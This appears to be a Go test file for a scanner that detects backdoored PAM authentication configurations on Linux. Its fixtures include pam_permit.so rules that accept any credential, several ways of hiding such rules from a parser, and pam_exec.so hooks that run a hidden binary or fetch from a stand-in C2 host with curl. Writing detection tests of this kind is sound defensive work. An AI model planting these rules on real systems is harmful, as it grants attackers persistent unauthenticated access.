/*
©AngelaMos | 2026
pam_test.go

Tests for the PAM scanner and for the auth stacks it follows

debianCommonAuth and the Fedora constants are auth rules from stock files,
which must not raise an alarm.

Tests:
  pam_permit.so counts only where it lets in a user without credentials
  A rule in capitals or brackets, split over lines or cut by comments is found
  A shared file is reported once, and a finding quotes the file it names
  Stacks that are shipped open are listed as information
  Each module that checks no credentials is tried in two small stacks
  A stack that never ends is followed in part, and that is recorded
  pam_exec.so is rated by the program it runs

Connects to:
  pam.go, pamstack.go - the code under test
  root_test.go - has assertSkipped()
  helpers_test.go - plants the files and compares the findings
*/

package scanner

import (
	"fmt"
	"slices"
	"strings"
	"testing"

	"github.com/CarterPerez-dev/sentinel/pkg/types"
)

func TestPAMScanner_BackdoorConfig(t *testing.T) {
	assertFixture(
		t, &PAMScanner{}, "/etc/pam.d/sshd", "pam/backdoor-pam",
		"HIGH pam_permit.so in auth context "+
			"(accepts any credential)",
	)
}

func TestPAMScanner_RulesSplitOverLines(t *testing.T) {
	const permit = "HIGH pam_permit.so in auth context " +
		"(accepts any credential)"

	tests := []struct {
		name    string
		content string
		want    []string
	}{
		{
			name:    "module on a continuation line",
			content: "auth sufficient \\\n  pam_permit.so\n",
			want:    []string{permit},
		},
		{
			name:    "every field on its own line",
			content: "auth \\\nsufficient \\\npam_permit.so\n",
			want:    []string{permit},
		},
		{
			name:    "blanks after the backslash",
			content: "auth sufficient \\ \t\n  pam_permit.so\n",
			want:    []string{permit},
		},
		{
			name: "comment inside a continued rule",
			content: "auth sufficient \\\n" +
				"# note\n" +
				"  pam_permit.so\n",
			want: []string{permit},
		},
		{
			name: "rule after a comment ending in a backslash",
			content: "# note \\\n" +
				"auth sufficient pam_permit.so\n",
			want: []string{permit},
		},
		{
			name: "rule after a trailing comment with a backslash",
			content: "session optional pam_umask.so # note \\\n" +
				"auth sufficient pam_permit.so\n",
			want: []string{permit},
		},
		{
			name: "rule after a continued rule cut off by a comment",
			content: "session optional pam_umask.so \\\n" +
				"# note\n" +
				"auth sufficient pam_permit.so\n",
			want: []string{permit},
		},
		{
			name: "other spelling of the type after a cut-off rule",
			content: "session optional pam_umask.so \\\n" +
				"\n" +
				"-AUTH sufficient pam_permit.so\n",
			want: []string{permit},
		},
		{
			name: "external command on a continuation line",
			content: "auth optional pam_exec.so \\\n" +
				"  /tmp/.hidden/hook\n",
			want: []string{
				"HIGH pam_exec.so runs external command",
			},
		},
		{
			name: "permit in a continued account rule",
			content: "account required \\\n" +
				"  pam_permit.so\n",
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			tree := t.TempDir()
			plantFile(
				t, tree, "/etc/pam.d/sshd",
				tt.content+"auth requisite pam_deny.so\n",
			)

			assertTitles(
				t, scanTree(t, &PAMScanner{}, tree), tt.want...,
			)
		})
	}
}

const debianCommonAuth = "auth\t[success=1 default=ignore]\t" +
	"pam_unix.so nullok\n" +
	"auth\trequisite\t\t\tpam_deny.so\n" +
	"auth\trequired\t\t\tpam_permit.so\n"

const (
	fedoraSELinuxRule = "auth     [success=done ignore=ignore " +
		"default=bad] pam_selinux_permit.so\n"
	fedoraPasswordAuth = "auth required pam_env.so\n" +
		"auth required pam_faildelay.so delay=2000000\n" +
		"auth sufficient pam_unix.so nullok\n" +
		"auth required pam_deny.so\n"
	fedoraLoginRules = "auth substack password-auth\n" +
		"auth optional pam_gnome_keyring.so\n" +
		"auth include postlogin\n"
)

func TestPAMScanner_ReportsWhereToLook(t *testing.T) {
	const (
		open    = "auth sufficient pam_permit.so"
		greeter = "auth required pam_permit.so"
	)

	tests := []struct {
		name  string
		files map[string]string
		want  []string
	}{
		{
			name: "stock Debian",
			files: map[string]string{
				"/etc/pam.d/common-auth": debianCommonAuth,
				"/etc/pam.d/sshd":        "@include common-auth\n",
			},
		},
		{
			name: "stock Fedora",
			files: map[string]string{
				"/etc/pam.d/password-auth": fedoraPasswordAuth,
				"/etc/pam.d/gdm-password": fedoraSELinuxRule +
					fedoraLoginRules,
				"/etc/pam.d/lightdm-autologin": fedoraSELinuxRule +
					"auth required pam_env.so\n" + greeter + "\n",
			},
			want: []string{
				"INFO /etc/pam.d/lightdm-autologin: " + greeter,
			},
		},
		{
			name: "line planted in a Fedora login screen",
			files: map[string]string{
				"/etc/pam.d/password-auth": fedoraPasswordAuth,
				"/etc/pam.d/gdm-password": fedoraSELinuxRule +
					open + "\n" + fedoraLoginRules,
			},
			want: []string{"HIGH /etc/pam.d/gdm-password: " + open},
		},
		{
			name: "file that several services include",
			files: map[string]string{
				"/etc/pam.d/common-auth": open + "\n" +
					debianCommonAuth,
				"/etc/pam.d/sshd": "@include common-auth\n",
				"/etc/pam.d/sudo": "auth include common-auth\n",
			},
			want: []string{"HIGH /etc/pam.d/common-auth: " + open},
		},
		{
			name: "service that skips into a harmless file",
			files: map[string]string{
				"/etc/pam.d/common-auth": debianCommonAuth,
				"/etc/pam.d/sshd": "auth [default=2] pam_deny.so\n" +
					"@include common-auth\n",
			},
			want: []string{
				"HIGH /etc/pam.d/sshd: @include common-auth",
			},
		},
		{
			name: "display manager",
			files: map[string]string{
				"/etc/pam.d/sddm-autologin":         greeter,
				"/etc/pam.d/sddm-greeter":           greeter,
				"/etc/pam.d/gdm-launch-environment": greeter,
			},
			want: []string{
				"INFO /etc/pam.d/gdm-launch-environment: " + greeter,
				"INFO /etc/pam.d/sddm-autologin: " + greeter,
				"INFO /etc/pam.d/sddm-greeter: " + greeter,
			},
		},
		{
			name: "stock Arch and openSUSE services without a login",
			files: map[string]string{
				"/etc/pam.d/system-services": open,
				"/usr/lib/pam.d/newusers":    greeter,
			},
			want: []string{
				"INFO /etc/pam.d/system-services: " + open,
				"INFO /usr/lib/pam.d/newusers: " + greeter,
			},
		},
		{
			name: "service that borrows from a display manager",
			files: map[string]string{
				"/etc/pam.d/sddm-greeter": greeter,
				"/etc/pam.d/sshd":         "@include sddm-greeter\n",
			},
			want: []string{
				"INFO /etc/pam.d/sddm-greeter: " + greeter,
				"HIGH /etc/pam.d/sshd: @include sddm-greeter",
			},
		},
		{
			name: "file outside the PAM directory",
			files: map[string]string{
				"/opt/.x/pam":     greeter + "\n" + open + "\n",
				"/etc/pam.d/sshd": "auth include /opt/.x/pam\n",
			},
			want: []string{
				"HIGH /etc/pam.d/sshd: auth include /opt/.x/pam",
			},
		},
		{
			name: "vendor directory",
			files: map[string]string{
				"/usr/lib/pam.d/polkit-1": open + "\n",
				"/usr/lib/pam.d/shared":   debianCommonAuth,
				"/etc/pam.d/sshd": "auth [default=2] pam_deny.so\n" +
					"auth include shared\n",
			},
			want: []string{
				"HIGH /etc/pam.d/sshd: auth include shared",
				"HIGH /usr/lib/pam.d/polkit-1: " + open,
			},
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			tree := t.TempDir()
			for path, content := range tt.files {
				plantFile(t, tree, path, content)
			}

			var got []string
			for _, f := range scanTree(t, &PAMScanner{}, tree) {
				got = append(got, fmt.Sprintf(
					"%s %s: %s", f.Severity.Label(), f.Path, f.Evidence,
				))
			}
			if !slices.Equal(got, tt.want) {
				t.Errorf("findings = %q, want %q", got, tt.want)
			}
		})
	}
}

func TestPAMScanner_PermitInAuthStack(t *testing.T) {
	const permit = "HIGH pam_permit.so in auth context " +
		"(accepts any credential)"

	tests := []struct {
		name  string
		stack string
		want  []string
	}{
		{
			name:  "behind a deny rule",
			stack: "@include common-auth\n",
		},
		{
			name: "sufficient on top",
			stack: "auth sufficient pam_permit.so\n" +
				"@include common-auth\n",
			want: []string{permit},
		},
		{
			name: "deny rule taken out",
			stack: "auth [success=1 default=ignore] pam_unix.so\n" +
				"auth required pam_permit.so\n",
			want: []string{permit},
		},
		{
			name: "failed login jumps over the deny rule",
			stack: "auth [success=1 default=1] pam_unix.so\n" +
				"auth requisite pam_deny.so\n" +
				"auth required pam_permit.so\n",
			want: []string{permit},
		},
		{
			name: "jump into an included file",
			stack: "auth [default=2] pam_deny.so\n" +
				"@include common-auth\n",
			want: []string{permit},
		},
		{
			name: "jump past the end",
			stack: "auth required pam_permit.so\n" +
				"auth [default=2] pam_deny.so\n" +
				"auth optional pam_env.so\n",
		},
		{
			name: "behind a required password check",
			stack: "auth required pam_unix.so\n" +
				"auth optional pam_permit.so\n",
		},
		{
			name: "in front of a required password check",
			stack: "auth optional pam_permit.so\n" +
				"auth required pam_unix.so\n",
		},
		{
			name: "after modules that turn nobody away",
			stack: "auth requisite pam_nologin.so\n" +
				"auth required pam_env.so\n" +
				"auth sufficient pam_permit.so\n" +
				"auth required pam_deny.so\n",
			want: []string{permit},
		},
		{
			name: "for one account only",
			stack: "auth sufficient pam_rootok.so\n" +
				"auth [success=ignore default=1] " +
				"pam_succeed_if.so user = backup\n" +
				"auth sufficient pam_permit.so\n" +
				"@include common-auth\n",
			want: []string{permit},
		},
		{
			name: "failure forgotten by a reset",
			stack: "auth required pam_unix.so\n" +
				"auth [default=reset] pam_env.so\n" +
				"auth required pam_permit.so\n",
			want: []string{permit},
		},
		{
			name: "result of a failed check taken as the answer",
			stack: "auth [default=ok] pam_unix.so\n" +
				"auth required pam_permit.so\n",
		},
		{
			name: "missing module and capital letters",
			stack: "-AUTH SUFFICIENT pam_permit.so\n" +
				"auth requisite pam_deny.so\n",
			want: []string{permit},
		},
		{
			name: "brackets around every field",
			stack: "[auth] [sufficient] [pam_permit.so]\n" +
				"auth requisite pam_deny.so\n",
			want: []string{permit},
		},
		{
			name: "blanks around the equals signs",
			stack: "auth [success = done default = ignore] " +
				"pam_permit.so\n" +
				"auth requisite pam_deny.so\n",
			want: []string{permit},
		},
		{
			name: "module given by its full path",
			stack: "auth sufficient /lib/security/pam_permit.so\n" +
				"auth requisite pam_deny.so\n",
			want: []string{permit},
		},
		{
			name: "settings given twice",
			stack: "auth [default=ignore default=die] pam_unix.so\n" +
				"auth [success=bad success=ok] pam_permit.so\n",
			want: []string{permit},
		},
		{
			name:  "answer that is ignored",
			stack: "auth [default=ignore] pam_permit.so\n",
		},
		{
			name: "reset behind a rule that ends the stack",
			stack: "auth requisite pam_unix.so\n" +
				"auth [default=reset] pam_env.so\n" +
				"auth required pam_permit.so\n",
		},
		{
			name: "substack that only answers for itself",
			stack: "auth substack /opt/pam/open\n" +
				"auth required pam_unix.so\n",
		},
		{
			name: "substack that lets everyone in",
			stack: "auth substack /opt/pam/open\n" +
				"auth optional pam_unix.so\n",
			want: []string{permit},
		},
		{
			name: "after a substack without a verdict",
			stack: "auth substack /opt/pam/neutral\n" +
				"auth sufficient pam_permit.so\n" +
				"auth requisite pam_deny.so\n",
			want: []string{permit},
		},
		{
			name: "jump over a substack",
			stack: "auth [default=1] pam_unix.so\n" +
				"auth substack /opt/pam/deny\n" +
				"auth required pam_permit.so\n",
			want: []string{permit},
		},
		{
			name: "after a file that does not exist",
			stack: "auth include missing\n" +
				"auth required pam_permit.so\n",
		},
		{
			name: "file named like a module",
			stack: "auth required pam_unix.so\n" +
				"auth required pam_permit.so\n",
		},
		{
			name: "included for accounts only",
			stack: "account include /opt/pam/open\n" +
				"auth requisite pam_deny.so\n",
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			tree := t.TempDir()
			for path, content := range map[string]string{
				"/etc/pam.d/common-auth": debianCommonAuth,
				"/etc/pam.d/pam_unix.so": "auth required pam_env.so\n",
				"/etc/pam.d/sshd":        tt.stack,
				"/opt/pam/open":          "auth sufficient pam_permit.so\n",
				"/opt/pam/neutral":       "auth required pam_env.so\n",
				"/opt/pam/deny":          "auth requisite pam_deny.so\n",
			} {
				plantFile(t, tree, path, content)
			}

			root := openRoot(t, tree)
			findings := (&PAMScanner{}).scanPamConfig(
				root, "/etc/pam.d/sshd",
			)
			assertTitles(t, findings, tt.want...)
			assertSkipped(t, root)
		})
	}
}

func TestPAMScanner_ModulesThatCheckNoCredentials(t *testing.T) {
	const (
		stepsOver = "auth required %s\n" +
			"auth sufficient pam_permit.so\n" +
			"auth requisite pam_deny.so\n"
		needsSuccess = "auth [success=1 default=ignore] %s\n" +
			"auth requisite pam_deny.so\n" +
			"auth required pam_permit.so\n"
	)

	opens := func(t *testing.T, stack, module string) bool {
		t.Helper()
		tree := t.TempDir()
		plantFile(
			t, tree, "/etc/pam.d/sshd", fmt.Sprintf(stack, module),
		)
		return len(openingRules(
			authStack(openRoot(t, tree), "/etc/pam.d/sshd"),
		)) > 0
	}

	for module, canSucceed := range map[string]bool{
		"pam_access.so":            true,
		"pam_canonicalize_user.so": false,
		"pam_debug.so":             true,
		"pam_echo.so":              true,
		"pam_env.so":               false,
		"pam_exec.so":              false,
		"pam_faildelay.so":         false,
		"pam_faillock.so":          true,
		"pam_filter.so":            true,
		"pam_ftp.so":               true,
		"pam_group.so":             false,
		"pam_issue.so":             false,
		"pam_keyinit.so":           false,
		"pam_lastlog.so":           true,
		"pam_lastlog2.so":          false,
		"pam_listfile.so":          true,
		"pam_localuser.so":         true,
		"pam_mail.so":              false,
		"pam_nologin.so":           false,
		"pam_postgresok.so":        true,
		"pam_rhosts.so":            true,
		"pam_rootok.so":            true,
		"pam_securetty.so":         true,
		"pam_selinux_permit.so":    true,
		"pam_sepermit.so":          true,
		"pam_shells.so":            true,
		"pam_stress.so":            true,
		"pam_succeed_if.so":        true,
		"pam_tally.so":             true,
		"pam_tally2.so":            true,
		"pam_timestamp.so":         true,
		"pam_usertype.so":          true,
		"pam_warn.so":              false,
		"pam_wheel.so":             true,
	} {
		t.Run(module, func(t *testing.T) {
			if !opens(t, stepsOver, module) {
				t.Error("counts as a module that refused the user")
			}
			if got := opens(t, needsSuccess, module); got != canSucceed {
				t.Errorf("can succeed = %v, want %v", got, canSucceed)
			}
		})
	}
}

func TestPAMScanner_EndlessStackIsFollowedInPart(t *testing.T) {
	const permit = "HIGH pam_permit.so in auth context " +
		"(accepts any credential)"

	tests := []struct {
		name  string
		stack string
		want  []string
	}{
		{
			name:  "file that includes itself twice",
			stack: strings.Repeat("auth include sshd\n", 2),
		},
		{
			name: "more rules than any real stack",
			stack: "auth optional pam_permit.so\n" +
				strings.Repeat("auth optional pam_env.so\n", pamMaxRules),
			want: []string{permit},
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			tree := t.TempDir()
			plantFile(t, tree, "/etc/pam.d/sshd", tt.stack)
			root := openRoot(t, tree)

			assertTitles(t, (&PAMScanner{}).Scan(root), tt.want...)
			assertSkipped(t, root, types.SkippedPath{
				Path: "/etc/pam.d/sshd", Reason: errPAMRules.Error(),
			})
		})
	}
}

func TestPAMScanner_CleanConfig(t *testing.T) {
	tree := t.TempDir()
	plantFile(
		t, tree, "/etc/pam.d/login",
		"auth required pam_unix.so\n"+
			"account required pam_unix.so\n",
	)

	assertTitles(t, scanTree(t, &PAMScanner{}, tree))
}

func TestPAMScanner_PamExec(t *testing.T) {
	tree := t.TempDir()
	plantFile(
		t, tree, "/etc/pam.d/login",
		"auth optional pam_exec.so /usr/local/bin/notify\n"+
			"auth optional pam_exec.so /tmp/.hidden/hook\n"+
			"auth optional pam_exec.so /usr/bin/curl http://c2/x\n",
	)

	assertTitles(
		t, scanTree(t, &PAMScanner{}, tree),
		"MEDIUM pam_exec.so runs external command",
		"HIGH pam_exec.so runs external command",
		"HIGH pam_exec.so runs external command",
	)
}
